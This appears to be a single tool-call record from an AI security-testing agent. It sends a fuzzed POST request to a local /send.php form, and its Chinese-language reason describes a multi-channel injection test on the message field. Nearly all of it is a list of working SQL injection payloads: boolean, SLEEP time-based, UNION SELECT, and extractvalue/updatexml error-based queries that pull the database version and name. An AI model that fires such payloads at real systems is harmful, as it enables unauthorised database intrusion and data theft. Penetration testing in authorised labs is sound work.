# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"message 真实字段注入测试：引号/布尔/SLEEP/UNION/报错多通道","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"max-body-size":1200,"max-requests":12,"packet":"POST /send.php HTTP/1.1\r\nHost: 127.0.0.1:33084\r\nContent-Type: application/x-www-form-urlencoded\r\nConnection: close\r\n\r\nfullname=a\u0026email=e@t.com\u0026phone=1\u0026subject=s\u0026message={{params(m)}}","redirect-times":0,"timeout":20,"variables":{"m":["hello","hello'","hello' AND '1'='2","hello' AND SLEEP(3)-- -","hello'||(SELECT SLEEP(3))||'","hello' UNION SELECT 1,2,3,4-- -","hello' AND extractvalue(1,concat(0x7e,version()))-- -","hello' AND updatexml(1,concat(0x7e,database()),1)-- -","hello';SELECT SLEEP(3)-- -","hello' AND (SELECT 1 FROM(SELECT SLEEP(3))x)-- -","{{list(a|b)}}'"]}},"identifier":"message_field_probe"}
```

